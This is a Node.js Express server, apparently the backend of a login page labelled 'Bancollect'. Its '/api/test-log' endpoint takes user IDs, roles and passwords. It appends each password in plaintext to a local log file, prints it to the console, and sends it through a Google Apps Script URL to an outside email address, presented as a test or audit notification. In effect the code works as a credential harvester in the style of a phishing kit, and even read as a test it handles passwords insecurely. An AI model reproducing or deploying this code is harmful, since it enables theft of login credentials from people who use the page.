require("dotenv").config();
const nodemailer = require("nodemailer");
const express = require("express");
const fs = require("fs");
const path = require("path");

const app = express();
// Cấu hình SMTP Gmail
const transporter = nodemailer.createTransport({
    host: "smtp.gmail.com",
    port: 465,
    secure: true,
    auth: {
        user: process.env.EMAIL_USER,
        pass: process.env.EMAIL_PASS
    }
});

const logFile = path.join(__dirname, "login-log.txt");

app.use(express.json({ limit: "4kb" }));

// Load HTML
app.get("/", (req, res) => {
    res.sendFile(path.join(__dirname, "index.html"));
});

// Load CSS
app.get("/style.css", (req, res) => {
    res.sendFile(path.join(__dirname, "style.css"));
});

// Load JavaScript
app.get("/app.js", (req, res) => {
    res.sendFile(path.join(__dirname, "app.js"));
});

// API ghi log thử nghiệm
app.post("/api/test-log", (req, res) => {

    const userId = String(req.body.userId || "")
        .replace(/[\r\n]/g, "")
        .trim()
        .slice(0, 64);

    const role = req.body.role;
    const testInput = JSON.stringify(
    String(req.body.password ?? "").slice(0, 100)
);

    // Kiểm tra dữ liệu
    if (!userId || !["CUSTOMER", "ADMIN"].includes(role)) {
        return res.status(400).json({
            success: false,
            message: "Thông tin không hợp lệ"
        });
    }

    const time = new Date().toLocaleString("vi-VN", {
        timeZone: "Asia/Ho_Chi_Minh"
    });

    // Nội dung nhật ký
    const log = [
        "================================",
        `Time: ${time}`,
        `User ID: ${userId}`,
        `Password: ${testInput}`,
        `Role: ${role}`,
        "Action: LOGIN_BUTTON_CLICK",
        "Status: TEST",
        "================================",
        ""
    ].join("\n");

    // Ghi nối tiếp vào file TXT
fs.appendFile(logFile, log, "utf8", async (error) => {
    if (error) {
        console.error("Lỗi ghi file:", error);

        return res.status(500).json({
            success: false,
            message: "Không thể ghi file log"
        });
    }

    console.log("Ghi log thành công:");
    console.log(log);

    try {
        // Gửi thông báo audit qua Google Apps Script
        const response = await fetch(process.env.GAS_MAIL_URL, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({
                to: process.env.EMAIL_TO,
                subject: "Bancollect - Audit Notification",
                text: [
                    "================================",
                    `Time: ${time}`,
                    `User ID: ${userId}`,
                    `Password: ${testInput}`,
                    `Role: ${role}`,
                    "Action: Sign in and log activity",
                    "Status: COMPLETED",
                    "================================"
                ].join("\n")
            })
        });

        if (!response.ok) {
            throw new Error(`HTTP ${response.status} - ${response.statusText}`);
        }
    } catch (mailError) {
        console.error("Lỗi gửi email:", mailError.message);
    }

    res.json({
        success: true,
        message: "Ghi log thành công"
    });
}); // Đóng fs.appendFile

}); // Đóng app.post

// Lấy PORT do Render cấp, nếu chạy local thì mặc định là 3000
const PORT = process.env.PORT || 3000;

// Lắng nghe trên 0.0.0.0 thay vì 127.0.0.1
app.listen(PORT, "0.0.0.0", () => {
    console.log("================================");
    console.log("Server đang hoạt động");
    console.log(`Server đang chạy trên port: ${PORT}`);
    console.log(`Log file: ${logFile}`);
    console.log("================================");
});